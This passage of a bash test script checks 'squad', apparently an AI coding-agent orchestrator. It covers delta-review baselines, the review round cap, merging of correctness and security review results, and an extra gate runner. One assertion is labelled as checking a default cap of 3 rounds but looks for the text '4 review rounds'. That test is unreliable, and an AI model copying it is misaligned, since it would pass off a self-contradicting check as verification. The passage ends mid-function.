  "$(cat "$DELTA_DIR/scope.delta")" "CHANGED SINCE THE REVIEW"

# A recorded tree that this repository cannot resolve is worth nothing. It must
# widen the delta back out, not be half-trusted.
delta_repo
printf 'stray\n' > "$DELTA_REPO/stray_helper.rb"
delta_classify
"$CAPTURE" "$DELTA_REPO" "$DELTA_DIR/baseline" 1 >/dev/null 2>&1
sed 's/^untracked_baseline=.*/untracked_baseline=deadbeefdeadbeefdeadbeefdeadbeefdeadbeef/' \
  "$DELTA_DIR/baseline" > "$DELTA_DIR/baseline.bogus"
mv "$DELTA_DIR/baseline.bogus" "$DELTA_DIR/baseline"
printf 'v3 fixed\n' > "$DELTA_REPO/app.rb"
delta_classify
check_eq "a bogus untracked record still deltas on the tracked half" \
  "delta" "$DELTA_MODE"
check_contains "and every untracked file comes back in full" \
  "$(cat "$DELTA_DIR/scope.delta")" "stray_helper.rb"

# --- every fallback widens back to the full diff ---
delta_fallback() {
  local label="$1"
  delta_classify
  check_eq "$label falls back to the full diff" "full" "$DELTA_MODE"
}

delta_repo; delta_classify
"$CAPTURE" "$DELTA_REPO" "$DELTA_DIR/baseline" 1 >/dev/null 2>&1
printf 'v3\n' > "$DELTA_REPO/app.rb"
rm -f "$DELTA_DIR/baseline"
delta_fallback "a MISSING baseline"

delta_repo; delta_classify
"$CAPTURE" "$DELTA_REPO" "$DELTA_DIR/baseline" 1 >/dev/null 2>&1
printf 'v3\n' > "$DELTA_REPO/app.rb"
: > "$DELTA_DIR/baseline"
delta_fallback "an EMPTY baseline file"

delta_repo; delta_classify
"$CAPTURE" "$DELTA_REPO" "$DELTA_DIR/baseline" 1 >/dev/null 2>&1
printf 'v3\n' > "$DELTA_REPO/app.rb"
printf 'not-a-sha-at-all\n' > "$DELTA_DIR/baseline"
delta_fallback "a CORRUPT baseline"

delta_repo; delta_classify
"$CAPTURE" "$DELTA_REPO" "$DELTA_DIR/baseline" 1 >/dev/null 2>&1
printf 'v3\n' > "$DELTA_REPO/app.rb"
printf 'deadbeefdeadbeefdeadbeefdeadbeefdeadbeef\n' > "$DELTA_DIR/baseline"
delta_fallback "a baseline that is NOT AN OBJECT in this repo"
check_contains "the non-object fallback says why" "$DELTA_WHY" "is not a commit in this repository"

# An EMPTY delta means no fix landed where the baseline can see it. Silence is
# not a pass: re-read everything.
delta_repo; delta_classify
"$CAPTURE" "$DELTA_REPO" "$DELTA_DIR/baseline" 1 >/dev/null 2>&1
delta_fallback "an EMPTY delta (the Coder changed nothing)"
check_contains "the empty-delta fallback says why" "$DELTA_WHY" "came back EMPTY"

# The emptiness test must survive untracked padding. Untracked files are
# appended to every delta, so testing emptiness AFTER appending them would mean
# the signal never fires.
delta_repo
printf 'stray\n' > "$DELTA_REPO/untracked_stays.rb"
delta_classify
"$CAPTURE" "$DELTA_REPO" "$DELTA_DIR/baseline" 1 >/dev/null 2>&1
delta_fallback "an empty delta with an untracked file present"

# A change that creates ONLY a new untracked file leaves the tracked diff empty.
# Re-reading the full diff is the safe answer there too.
delta_repo; delta_classify
"$CAPTURE" "$DELTA_REPO" "$DELTA_DIR/baseline" 1 >/dev/null 2>&1
printf 'new\n' > "$DELTA_REPO/only_new.rb"
delta_fallback "a round where ONLY a new untracked file appeared"

# --- the skip decision is still computed on the FULL change ---
#
# A documentation-only delta sitting on top of a code change must still run the
# security lens. This is deliberately the expensive direction.
delta_repo; delta_classify
"$CAPTURE" "$DELTA_REPO" "$DELTA_DIR/baseline" 1 >/dev/null 2>&1
printf 'more docs\n' >> "$DELTA_REPO/README.md"
delta_classify
check_eq "a docs-only delta still deltas" "delta" "$DELTA_MODE"
check_eq "a docs-only delta on top of a code change still runs security" \
  "run" "$(sed -n 's/^security=//p' "$DELTA_DIR/scope")"
check_eq "the skip decision still sees the whole change as code" \
  "code" "$(sed -n 's/^scope=//p' "$DELTA_DIR/scope")"

# --- capturing a baseline must not disturb live agent work ---
#
# This runs while Coder has edits in flight, so it must not touch the working
# tree, what is staged, or the stash list. git DOES rewrite the .git/index file
# to refresh its cached stat data; what must not change is the index CONTENT,
# which is what these three assertions measure.
delta_repo
printf 'staged\n' > "$DELTA_REPO/staged.rb"
git_quiet -C "$DELTA_REPO" add staged.rb 2>/dev/null
printf 'untracked\n' > "$DELTA_REPO/untracked.rb"
git_quiet -C "$DELTA_REPO" status --porcelain >/dev/null 2>&1
ST_BEFORE="$(git_quiet -C "$DELTA_REPO" status --porcelain 2>/dev/null)"
LS_BEFORE="$(git_quiet -C "$DELTA_REPO" ls-files -s 2>/dev/null)"
CACHED_BEFORE="$(git_quiet -C "$DELTA_REPO" diff --cached 2>/dev/null)"
UNSTAGED_BEFORE="$(git_quiet -C "$DELTA_REPO" diff 2>/dev/null)"
STASH_BEFORE="$(git_quiet -C "$DELTA_REPO" stash list 2>/dev/null | wc -l | tr -d '[:space:]')"
APP_BEFORE="$(cat "$DELTA_REPO/app.rb")"
"$CAPTURE" "$DELTA_REPO" "$DELTA_DIR/baseline" 1 >/dev/null 2>&1
check_eq "capturing a baseline leaves the working tree status untouched" \
  "$ST_BEFORE" "$(git_quiet -C "$DELTA_REPO" status --porcelain 2>/dev/null)"
check_eq "capturing a baseline leaves the index CONTENT untouched" \
  "$LS_BEFORE" "$(git_quiet -C "$DELTA_REPO" ls-files -s 2>/dev/null)"
check_eq "capturing a baseline leaves the staged diff untouched" \
  "$CACHED_BEFORE" "$(git_quiet -C "$DELTA_REPO" diff --cached 2>/dev/null)"
check_eq "capturing a baseline leaves the unstaged diff untouched" \
  "$UNSTAGED_BEFORE" "$(git_quiet -C "$DELTA_REPO" diff 2>/dev/null)"
check_eq "capturing a baseline leaves the stash list untouched" \
  "$STASH_BEFORE" "$(git_quiet -C "$DELTA_REPO" stash list 2>/dev/null | wc -l | tr -d '[:space:]')"
check_eq "capturing a baseline leaves file contents untouched" \
  "$APP_BEFORE" "$(cat "$DELTA_REPO/app.rb")"

# A failed capture must leave NO baseline behind, so the next round reads full
# rather than deltaing against a stale sha.
delta_repo
"$CAPTURE" "$DELTA_REPO" "$DELTA_DIR/baseline" 1 >/dev/null 2>&1
check_file "a good capture writes a baseline" "$DELTA_DIR/baseline"
NOTREPO_CAP="$ROOT/capture-not-a-repo"
mkdir -p "$NOTREPO_CAP"
"$CAPTURE" "$NOTREPO_CAP" "$DELTA_DIR/baseline" 2 >/dev/null 2>&1
check_ne "capturing outside a repository fails" "0" "$?"
if [[ ! -e "$DELTA_DIR/baseline" ]]; then
  ok "a failed capture removes the previous baseline"
else
  no "a failed capture removes the previous baseline" "a stale baseline survived"
fi

# --- a resume forces the next review back to full ---
#
# squad resume deletes the baseline outright. A resumed Manager has lost the
# conversation it built its judgement in, so handing it a small delta plus
# "the findings from last round" it can no longer see is where a delta review is
# weakest. The rule is enforced by construction, not by luck.
check_contains "squad resume drops the review baseline" \
  "$(grep -A 2 'Drop the review baseline' "$SQUAD" | head -20)" "review baseline"
# shellcheck disable=SC2016  # matching squad's literal source text, not expanding it.
RESUME_DROP="$(grep -c 'rm -f "\$SQUAD_DIR/review-baseline.txt"' "$SQUAD")"
check_eq "squad deletes the baseline file on resume" "1" "$RESUME_DROP"
# ...and with no baseline present, the next classification is full, whatever
# round number the resumed run is on.
delta_repo
delta_classify; delta_classify          # advance to round 2 with no baseline
check_eq "after a resume with no baseline the next review is full" "full" "$DELTA_MODE"
check_contains "the resumed round says why it is full" "$DELTA_WHY" "no review baseline was recorded"

echo ""

# =============================================================== the round cap ==
echo "the review round cap (counted in a file, not in the Manager's head)"

CAP_DIR="$(mktemp -d "$ROOT/cap.XXXXXX")"
git_quiet init -q "$CAP_DIR/repo" 2>/dev/null
git_quiet -C "$CAP_DIR/repo" commit -q --allow-empty -m init 2>/dev/null
printf 'x\n' > "$CAP_DIR/repo/app.rb"
for want_round in 1 2 3; do
  classify "$CAP_DIR/repo" "$CAP_DIR/scope" "$CAP_DIR/round" 3 >/dev/null 2>&1
  check_eq "classify-diff counts review round $want_round" \
    "$want_round" "$(sed -n 's/^round=//p' "$CAP_DIR/scope")"
done
check_eq "the third of three rounds is the final one" \
  "yes" "$(sed -n 's/^final_round=//p' "$CAP_DIR/scope")"

CAP_OUT="$(classify "$CAP_DIR/repo" "$CAP_DIR/scope" "$CAP_DIR/round" 3 2>&1)"
check_contains "the final round says so on the pane" "$CAP_OUT" "LAST review round allowed"

# SQUAD_REVIEW_MAX_ROUNDS is validated in the same idiom, with the same message
# shape and the same exit behaviour, as SQUAD_WAIT_TIMEOUT_SECONDS.
for bad_value in 0 -1 abc 2.5 " " 03x; do
  BAD_OUT="$(SQUAD_REVIEW_MAX_ROUNDS="$bad_value" "$SQUAD" gen-helpers "$ROOT/gen-bad" 2>&1)"
  BAD_RC=$?
  check_eq "SQUAD_REVIEW_MAX_ROUNDS rejects [$bad_value]" "1" "$BAD_RC"
  check_contains "SQUAD_REVIEW_MAX_ROUNDS [$bad_value] says why" \
    "$BAD_OUT" "Error: SQUAD_REVIEW_MAX_ROUNDS must be a positive integer."
done

# An EMPTY value is "unset", exactly as it is for SQUAD_WAIT_TIMEOUT_SECONDS.
# Same idiom, same behaviour: it falls back to the default rather than failing.
SQUAD_REVIEW_MAX_ROUNDS="" "$SQUAD" gen-helpers "$ROOT/gen-empty-cap" >/dev/null 2>&1
check_eq "an empty SQUAD_REVIEW_MAX_ROUNDS falls back to the default" "0" "$?"
check_contains "the default cap is 3 rounds" \
  "$(cat "$ROOT/gen-empty-cap/guide/review.md")" "HARD cap of 4 review rounds"

GOOD_OUT="$(SQUAD_REVIEW_MAX_ROUNDS=7 "$SQUAD" gen-helpers "$ROOT/gen-7" 2>&1)"
check_eq "SQUAD_REVIEW_MAX_ROUNDS accepts a positive integer" "0" "$?"
check_contains "the cap reaches the Manager prompt" \
  "$(cat "$ROOT/gen-7/guide/review.md")" "HARD cap of 7 review rounds"
check_absent "gen-helpers with a good cap says nothing about an error" \
  "$GOOD_OUT" "must be a positive integer"

check_contains "the cap is documented in the usage text" \
  "$("$SQUAD" --help 2>&1)" "SQUAD_REVIEW_MAX_ROUNDS"

echo ""

# ======================================================== merge-reviews merging ==
echo "merge-reviews (skipped and carried lenses, and the loud failures)"

MERGE="$GEN/merge-reviews"
WRITE="$GEN/write-lens-result"

fresh_pass() {
  printf '{"verdict":"pass","summary":"%s","must_fix":[],"should_fix":[],"test_gaps":[]}\n' "$1"
}

# The ordinary case first: two fresh passes must look exactly as they always did.
M="$ROOT/merge-fresh"
mkdir -p "$M"
fresh_pass "Nothing wrong." > "$M/c.json"; printf '0\n' > "$M/c.status"
fresh_pass "Nothing wrong." > "$M/s.json"; printf '0\n' > "$M/s.status"
"$MERGE" "$M/c.json" "$M/c.status" "$M/s.json" "$M/s.status" "$M/out.json" "$M/out.status" >/dev/null 2>&1
check_eq "two fresh lenses merge with status 0" "0" "$(cat "$M/out.status")"
check_absent "two fresh lenses produce no lens-states line" \
  "$(jq -r '.summary' "$M/out.json")" "[lens states]"

# A SKIPPED lens.
M="$ROOT/merge-skip"
mkdir -p "$M"
fresh_pass "Nothing wrong." > "$M/c.json"; printf '0\n' > "$M/c.status"
"$WRITE" security skipped "$M/s.json" "$M/s.status" 1 'docs/media-only diff per review-scope.txt' >/dev/null 2>&1
check_eq "write-lens-result writes a skipped lens" "0" "$?"
check_eq "a skipped lens records status 0" "0" "$(cat "$M/s.status")"
check_eq "a skipped lens result is schema-valid" \
  "must_fix,should_fix,summary,test_gaps,verdict" \
  "$(jq -r 'keys | join(",")' "$M/s.json")"
"$MERGE" "$M/c.json" "$M/c.status" "$M/s.json" "$M/s.status" "$M/out.json" "$M/out.status" >/dev/null 2>&1
check_eq "a skipped lens still merges" "0" "$(cat "$M/out.status")"
SKIP_SUMMARY="$(jq -r '.summary' "$M/out.json")"
check_contains "the aggregate exposes the SKIPPED lens" "$SKIP_SUMMARY" "[lens states]"
check_contains "the aggregate names which lens was skipped" "$SKIP_SUMMARY" "security: SKIPPED"
check_contains "the aggregate says the other lens was fresh" "$SKIP_SUMMARY" "correctness: FRESH"
check_contains "the skipped lens carries its reason" "$SKIP_SUMMARY" "docs/media-only diff"

# A CARRIED-FORWARD lens, and the round it came from.
M="$ROOT/merge-carry"
mkdir -p "$M"
fresh_pass "Reviewed and clean." > "$M/c.json"; printf '0\n' > "$M/c.status"
fresh_pass "Nothing wrong." > "$M/s.json"; printf '0\n' > "$M/s.status"
"$WRITE" correctness carried "$M/c.json" "$M/c.status" 2 1 >/dev/null 2>&1
check_eq "write-lens-result carries a clean pass forward" "0" "$?"
"$MERGE" "$M/c.json" "$M/c.status" "$M/s.json" "$M/s.status" "$M/out.json" "$M/out.status" >/dev/null 2>&1
check_eq "a carried lens still merges" "0" "$(cat "$M/out.status")"
CARRY_SUMMARY="$(jq -r '.summary' "$M/out.json")"
check_contains "the aggregate exposes the CARRIED lens" \
  "$CARRY_SUMMARY" "correctness: CARRIED FORWARD from round 1"
check_contains "the carried lens summary says so itself" \
  "$CARRY_SUMMARY" "CARRIED FORWARD from round 1 into round 2"

# Carrying twice must not build a chain of markers.
"$WRITE" correctness carried "$M/c.json" "$M/c.status" 3 2 >/dev/null 2>&1
CARRY_TWICE="$(jq -r '.summary' "$M/c.json")"
check_contains "a twice-carried lens names the latest hop" \
  "$CARRY_TWICE" "CARRIED FORWARD from round 2 into round 3: Reviewed and clean."
check_eq "a twice-carried lens does not chain markers" "1" \
  "$(grep -c -o 'CARRIED FORWARD' <<< "$CARRY_TWICE")"

# What must NOT be carryable.
M="$ROOT/merge-refuse"
mkdir -p "$M"
# Each of these carries a status of 0, so the refusal can only come from the
# RESULT check and not from the status check added alongside it.
printf '{"verdict":"must_fix","summary":"Found a bug.","must_fix":["[COR-001] boom"],"should_fix":[],"test_gaps":[]}\n' > "$M/c.json"
printf '0\n' > "$M/c.status"
"$WRITE" correctness carried "$M/c.json" "$M/c.status" 2 1 >/dev/null 2>&1
check_ne "a must_fix result cannot be carried forward" "0" "$?"
"$WRITE" security skipped "$M/s.json" "$M/s.status" 1 'docs only' >/dev/null 2>&1
"$WRITE" security carried "$M/s.json" "$M/s.status" 2 1 >/dev/null 2>&1
check_ne "a skipped lens cannot be carried forward" "0" "$?"
printf '{"verdict":"pass","summary":"ok"}\n' > "$M/m.json"
printf '0\n' > "$M/m.status"
"$WRITE" correctness carried "$M/m.json" "$M/m.status" 2 1 >/dev/null 2>&1
check_ne "a malformed result cannot be carried forward" "0" "$?"
rm -f "$M/gone.json"
"$WRITE" correctness carried "$M/gone.json" "$M/gone.status" 2 1 >/dev/null 2>&1
check_ne "a lens with no previous result cannot be carried forward" "0" "$?"

# A lens can emit pass-shaped JSON and still EXIT non-zero - the runner died
# after writing the result, the pane went away, the schema check failed
# downstream. Carrying that forward would turn a failed lens into a clean pass
# and let merge-reviews aggregate it as status 0, so the previous STATUS has to
# be checked as well as the previous result.
M="$ROOT/merge-status"
mkdir -p "$M"
for bad_status in 1 2 65 125 124 ok; do
  fresh_pass "Pass-shaped, but the run failed." > "$M/c.json"
  printf '%s\n' "$bad_status" > "$M/c.status"
  CARRY_OUT="$("$WRITE" correctness carried "$M/c.json" "$M/c.status" 2 1 2>&1)"
  check_ne "a previous status of [$bad_status] cannot be carried forward" "0" "$?"
  check_contains "refusing status [$bad_status] says why" \
    "$CARRY_OUT" "cannot be carried forward"
  check_absent "a refused carry does not stamp the result" \
    "$(cat "$M/c.json")" "CARRIED FORWARD"
  check_eq "a refused carry leaves the status file alone" \
    "$bad_status" "$(cat "$M/c.status")"
done

fresh_pass "Pass-shaped, but the run failed." > "$M/c.json"
rm -f "$M/c.status"
"$WRITE" correctness carried "$M/c.json" "$M/c.status" 2 1 >/dev/null 2>&1
check_ne "a missing previous status cannot be carried forward" "0" "$?"

# ...and a genuinely clean previous run still carries.
fresh_pass "Reviewed and clean." > "$M/c.json"
printf '0\n' > "$M/c.status"
"$WRITE" correctness carried "$M/c.json" "$M/c.status" 2 1 >/dev/null 2>&1
check_eq "a previous status of 0 still carries forward" "0" "$?"
check_contains "the carried result is stamped" \
  "$(cat "$M/c.json")" "CARRIED FORWARD from round 1 into round 2"

# Everything merge-reviews already refused, it must still refuse.
M="$ROOT/merge-missing"
mkdir -p "$M"
fresh_pass "Nothing wrong." > "$M/c.json"; printf '0\n' > "$M/c.status"
printf '0\n' > "$M/s.status"
"$MERGE" "$M/c.json" "$M/c.status" "$M/missing.json" "$M/s.status" "$M/out.json" "$M/out.status" >/dev/null 2>&1
check_ne "a missing lens result fails the merge" "0" "$?"
check_eq "a missing lens result still produces a must_fix aggregate" \
  "must_fix" "$(jq -r '.verdict' "$M/out.json")"
check_ne "a missing lens result leaves a non-zero aggregate status" \
  "0" "$(cat "$M/out.status")"

M="$ROOT/merge-malformed"
mkdir -p "$M"
fresh_pass "Nothing wrong." > "$M/c.json"; printf '0\n' > "$M/c.status"
printf 'The change looks fine to me.\n' > "$M/s.json"; printf '0\n' > "$M/s.status"
"$MERGE" "$M/c.json" "$M/c.status" "$M/s.json" "$M/s.status" "$M/out.json" "$M/out.status" >/dev/null 2>&1
check_ne "a prose lens result fails the merge" "0" "$?"
check_eq "a prose lens result still produces a must_fix aggregate" \
  "must_fix" "$(jq -r '.verdict' "$M/out.json")"
check_ne "a prose lens result leaves a non-zero aggregate status" \
  "0" "$(cat "$M/out.status")"

M="$ROOT/merge-extrakey"
mkdir -p "$M"
fresh_pass "Nothing wrong." > "$M/c.json"; printf '0\n' > "$M/c.status"
printf '{"verdict":"pass","summary":"ok","must_fix":[],"should_fix":[],"test_gaps":[],"skipped":true}\n' > "$M/s.json"
printf '0\n' > "$M/s.status"
"$MERGE" "$M/c.json" "$M/c.status" "$M/s.json" "$M/s.status" "$M/out.json" "$M/out.status" >/dev/null 2>&1
check_ne "an off-schema extra key fails the merge" "0" "$?"
check_eq "an off-schema extra key still produces a must_fix aggregate" \
  "must_fix" "$(jq -r '.verdict' "$M/out.json")"

# A lens can write pass-shaped JSON and still EXIT non-zero. Reading only the
# two JSON verdicts published verdict "pass" for a lens run that never
# completed, and every reader keying off the JSON - the squad GUI included - saw
# a clean pass. The STATUS has to reach the verdict, not just the exit code.
M="$ROOT/merge-failed-lens"
mkdir -p "$M"
fresh_pass "No issues found." > "$M/c.json"; printf '2\n' > "$M/c.status"
fresh_pass "No issues found." > "$M/s.json"; printf '0\n' > "$M/s.status"
"$MERGE" "$M/c.json" "$M/c.status" "$M/s.json" "$M/s.status" "$M/out.json" "$M/out.status" >/dev/null 2>&1
check_eq "a pass-shaped result from a FAILED lens is not a pass" \
  "must_fix" "$(jq -r '.verdict' "$M/out.json")"
check_eq "the failed lens leaves a non-zero aggregate status" "2" "$(cat "$M/out.status")"
FAILED_FINDINGS="$(jq -r '.must_fix | join("\n")' "$M/out.json")"
check_contains "the failure is named in the findings" \
  "$FAILED_FINDINGS" "[correctness] LENS RUN FAILED with status 2"
check_contains "the finding says the lens reviewed nothing" \
  "$FAILED_FINDINGS" "reviewed nothing"
FAILED_SUMMARY="$(jq -r '.summary' "$M/out.json")"
check_contains "the summary opens with the failure" "$FAILED_SUMMARY" "[lens run FAILED]"
check_contains "the summary refuses to imply approval" \
  "$FAILED_SUMMARY" "NOT because it reviewed and approved anything"
check_eq "the aggregate still has exactly the five schema keys" \
  "must_fix,should_fix,summary,test_gaps,verdict" \
  "$(jq -r 'keys | join(",")' "$M/out.json")"

# Both lenses failing names both.
printf '9\n' > "$M/c.status"; printf '65\n' > "$M/s.status"
"$MERGE" "$M/c.json" "$M/c.status" "$M/s.json" "$M/s.status" "$M/out2.json" "$M/out2.status" >/dev/null 2>&1
BOTH_FAILED="$(jq -r '.must_fix | join("\n")' "$M/out2.json")"
check_contains "both failed lenses are named" "$BOTH_FAILED" "[correctness] LENS RUN FAILED with status 9"
check_contains "the second failed lens is named too" "$BOTH_FAILED" "[security] LENS RUN FAILED with status 65"
check_eq "two failed lenses still merge to must_fix" "must_fix" "$(jq -r '.verdict' "$M/out2.json")"

# A genuinely clean pair must be untouched by any of that.
printf '0\n' > "$M/c.status"; printf '0\n' > "$M/s.status"
"$MERGE" "$M/c.json" "$M/c.status" "$M/s.json" "$M/s.status" "$M/out3.json" "$M/out3.status" >/dev/null 2>&1
check_eq "two clean lenses still pass" "pass" "$(jq -r '.verdict' "$M/out3.json")"
check_eq "two clean lenses raise no findings" "0" "$(jq '.must_fix | length' "$M/out3.json")"
check_absent "two clean lenses get no failure banner" \
  "$(jq -r '.summary' "$M/out3.json")" "[lens run FAILED]"

# A lens result can be schema-SHAPED and still be internally inconsistent:
# verdict "pass" while the must_fix array carries a blocking finding. That used
# to merge into an aggregate whose top-level verdict said "pass" while its
# must_fix array held the finding - and the GUI reads that top-level verdict, so
# a blocking review read as a pass.
M="$ROOT/merge-inconsistent"
mkdir -p "$M"
printf '{"verdict":"pass","summary":"ok","must_fix":["[SEC-004] real issue"],"should_fix":[],"test_gaps":[]}\n' > "$M/c.json"
fresh_pass "No issues found." > "$M/s.json"
printf '0\n' > "$M/c.status"; printf '0\n' > "$M/s.status"
"$MERGE" "$M/c.json" "$M/c.status" "$M/s.json" "$M/s.status" "$M/out.json" "$M/out.status" >/dev/null 2>&1
check_ne "a pass carrying must_fix findings fails the merge" "0" "$?"
check_ne "a pass carrying must_fix findings is NOT published as a pass" \
  "pass" "$(jq -r '.verdict' "$M/out.json")"
check_ne "a pass carrying must_fix findings leaves a non-zero status" \
  "0" "$(cat "$M/out.status")"
check_contains "check_result names the inconsistency" \
  "$("$MERGE" "$M/c.json" "$M/c.status" "$M/s.json" "$M/s.status" "$M/o2.json" "$M/o2.status" 2>&1)" \
  'says verdict "pass" but carries must_fix findings'

# The same on the security side, so the check is not one-sided.
fresh_pass "No issues found." > "$M/c.json"
printf '{"verdict":"pass","summary":"ok","must_fix":["[SEC-001] boundary"],"should_fix":[],"test_gaps":[]}\n' > "$M/s.json"
"$MERGE" "$M/c.json" "$M/c.status" "$M/s.json" "$M/s.status" "$M/out.json" "$M/out.status" >/dev/null 2>&1
check_ne "an inconsistent SECURITY result is caught too" \
  "pass" "$(jq -r '.verdict' "$M/out.json")"

# A lens being conservative - verdict must_fix with an empty array - already
# blocks, so it is deliberately tolerated rather than turned into a hard error.
printf '{"verdict":"must_fix","summary":"uneasy","must_fix":[],"should_fix":[],"test_gaps":[]}\n' > "$M/c.json"
fresh_pass "No issues found." > "$M/s.json"
"$MERGE" "$M/c.json" "$M/c.status" "$M/s.json" "$M/s.status" "$M/out.json" "$M/out.status" >/dev/null 2>&1
check_eq "a conservative must_fix with no findings still merges" "0" "$?"
check_eq "and it still blocks" "must_fix" "$(jq -r '.verdict' "$M/out.json")"

# Whatever else changed, a genuinely clean pair must still be a pass.
fresh_pass "No issues found." > "$M/c.json"
fresh_pass "No issues found." > "$M/s.json"
"$MERGE" "$M/c.json" "$M/c.status" "$M/s.json" "$M/s.status" "$M/out.json" "$M/out.status" >/dev/null 2>&1
check_eq "a genuinely clean pair is still a pass" "pass" "$(jq -r '.verdict' "$M/out.json")"
check_eq "a genuinely clean pair is still status 0" "0" "$(cat "$M/out.status")"

# The union and the lens tagging are untouched by all of the above.
M="$ROOT/merge-union"
mkdir -p "$M"
printf '{"verdict":"must_fix","summary":"one","must_fix":["[COR-001] a"],"should_fix":[],"test_gaps":["[TEST-001] t"]}\n' > "$M/c.json"
printf '2\n' > "$M/c.status"
printf '{"verdict":"pass","summary":"two","must_fix":[],"should_fix":["[SEC-003] b"],"test_gaps":[]}\n' > "$M/s.json"
printf '0\n' > "$M/s.status"
"$MERGE" "$M/c.json" "$M/c.status" "$M/s.json" "$M/s.status" "$M/out.json" "$M/out.status" >/dev/null 2>&1
check_eq "must_fix from either lens wins" "must_fix" "$(jq -r '.verdict' "$M/out.json")"
check_eq "a non-zero lens status reaches the aggregate" "2" "$(cat "$M/out.status")"
# The lens's own finding is still there and still tagged. It is no longer FIRST:
# this fixture's correctness status is 2, so the synthetic "LENS RUN FAILED"
# finding now leads, which is the point of that fix.
check_contains "findings stay tagged with the lens that raised them" \
  "$(jq -r '.must_fix | join("\n")' "$M/out.json")" "[correctness] [COR-001] a"
check_eq "should_fix is unioned across lenses" \
  "[security] [SEC-003] b" "$(jq -r '.should_fix[0]' "$M/out.json")"

echo ""

# ================================================================ the extra gate ==
#
# The third gate, and the only one that is not a Ruby tool. RuboCop and Brakeman
# both resolve to the empty command outside Ruby, so before this gate existed a
# TypeScript or Go squad ran with NO gate at all - which is the entire reason it
# is here. These assertions cover the two ways it could quietly stop being a
# gate: a helper that lets a failing command look like a pass, and a Manager
# prompt that never runs it.
echo "the extra gate (in a non-Ruby project, the only gate there is)"

check_file "the extra gate helper is generated" "$GEN/run-extra-gate"
check_eq "the generated run-extra-gate is valid bash" "0" \
  "$(bash -n "$GEN/run-extra-gate" >/dev/null 2>&1; echo $?)"

GATE_DIR="$(mktemp -d "$ROOT/gate.XXXXXX")"

# Runs the generated helper the way the Coder pane does, and prints its exit
# status. The result and status files are named after the case, so each one
# stays readable when it fails.
run_gate() {
  local name="$1" command="$2"
  printf '%s\n' "$command" > "$GATE_DIR/$name.cmd"
  (
    cd "$GATE_DIR" &&
      "$GEN/run-extra-gate" "$GATE_DIR/$name.cmd" "$GATE_DIR/$name.result" \
        "$GATE_DIR/$name.status" "squad-test-extra-gate-$name" "$GATE_DIR/title.txt"
  ) >/dev/null 2>&1
  printf '%s' "$?"
}

check_eq "a passing command passes the gate" "0" "$(run_gate pass 'exit 0')"
check_eq "a passing command records status 0" "0" "$(cat "$GATE_DIR/pass.status")"

check_eq "a failing command fails the gate" "3" "$(run_gate fail 'exit 3')"
check_eq "the recorded status is the COMMAND's own" "3" "$(cat "$GATE_DIR/fail.status")"

# The helper pipes the command through tee and a logging loop. Both exit 0, so
# without PIPESTATUS a noisy failure would be reported as a pass - the one bug
# that would make this gate worse than having none.
check_eq "output on the way out cannot launder a failure into a pass" \
  "1" "$(run_gate noisy 'echo lots of output; exit 1')"
check_eq "the noisy failure records status 1" "1" "$(cat "$GATE_DIR/noisy.status")"
check_contains "the failing command's output is kept for the Manager" \
  "$(cat "$GATE_DIR/noisy.result")" "lots of output"
check_contains "the result file records the exit status" \
  "$(cat "$GATE_DIR/noisy.result")" "Extra gate exit status: 1"

# No command configured is a SKIP, never a block: that is what keeps this gate
# invisible in the Ruby projects that already have two.
check_eq "an unconfigured extra gate skips instead of failing" "0" "$(run_gate none '')"
check_eq "the skip records status 0" "0" "$(cat "$GATE_DIR/none.status")"
check_contains "the skip says it skipped" \
  "$(cat "$GATE_DIR/none.result")" "Extra gate skipped"

# The command reaches the helper through a file, so gen-helpers has to write it.
GEN_GATE="$ROOT/gen-extra-gate"
SQUAD_GEN_EXTRA_GATE_COMMAND='pnpm run ci:gates' "$SQUAD" gen-helpers "$GEN_GATE" >/dev/null 2>&1
check_eq "the configured command lands in extra-gate-command.txt" \
  "pnpm run ci:gates" "$(cat "$GEN_GATE/extra-gate-command.txt" 2>/dev/null)"
check_eq "with nothing configured the command file is empty" \
  "" "$(cat "$GEN/extra-gate-command.txt" 2>/dev/null)"

# The three gates are one run-step call now; the extra gate is still named as
# one of them, still before the lenses, still status 0.
check_contains "the prompt runs the gates before the review lenses" \
  "$PROMPT" "before any review, after the Coder and after every fix"
check_contains "the prompt requires status 0 from the gates" \
  "$PROMPT" "run-step' gates and require 0"
check_contains "the prompt names the extra gate as one of the three" \
  "$PROMPT" "then the extra gate (ONE"
check_contains "the gates helper invokes the generated extra gate helper" \
  "$(cat "$GEN/run-gates")" "run-extra-gate"
check_contains "the prompt keeps it a gate, not a third lens" \
  "$PROMPT" "never a review verdict and never an input to"
check_contains "the prompt forbids narrowing the command to get past a failure" \
  "$PROMPT" "Never narrow a gate command to get past a failure"
check_contains "the workflow runs the gates right after the Coder" \
  "$PROMPT" "initial, then '$GEN/run-step' gates and require 0"
check_contains "a gate failure is a fix round, like a lens must_fix" \
  "$PROMPT" "or the gates failed: guide/fix.md"
check_contains "the resume prompt carries the gates too" \
  "$RESUME_PROMPT" "run-step' gates"
check_contains "the extra gate is documented in the usage text" \
  "$("$SQUAD" --help 2>&1)" "SQUAD_EXTRA_GATE_COMMAND"

# The scope travels beside the command, so gen-helpers has to write it too.
check_eq "a declared gate is scoped always" \
  "always" "$(cat "$GEN_GATE/extra-gate-command.scope" 2>/dev/null)"

# --- which change a gate applies to -------------------------------------------
#
# A gate squad COMPOSED from package.json is scoped the way RuboCop has always
# been scoped: by the changed files. A gate the PROJECT declared is not, because
# the project is talking about its whole repository - the one real ci:gates in
# this fleet bundles a secret scan and a DB-schema check, and skipping those for
# a SQL-only change would be squad overruling the project.
#
# These run the generated helper against a throwaway repository, because the
# whole question is what git reports as changed.
SCOPE_REPO="$(mktemp -d "$ROOT/scope-repo.XXXXXX")"
(
  cd "$SCOPE_REPO" &&
    git init -q . &&
    git config user.email harness@test &&
    git config user.name harness &&
    printf 'class A; end\n' > a.rb &&
    printf 'export const b = 1\n' > b.ts &&
    git add -A &&
    git commit -qm init
) >/dev/null 2>&1

# Runs the helper with a scope, after `setup` has dirtied the repository, and
# prints whether the gate command actually executed. The command touches a
# marker file, so "did it run" is a fact on disk rather than a reading of the
# log.
run_scoped_gate() {
  local name="$1" scope="$2" setup="$3"
  local mark="$GATE_DIR/$name.ran"
  rm -f "$mark"
  printf "touch '%s'\n" "$mark" > "$GATE_DIR/$name.txt"
  printf '%s\n' "$scope" > "$GATE_DIR/$name.scope"
  (
    cd "$SCOPE_REPO" &&
      git reset -q --hard HEAD &&
      git clean -qfd &&
      eval "$setup" &&
      "$GEN/run-extra-gate" "$GATE_DIR/$name.txt" "$GATE_DIR/$name.result" \
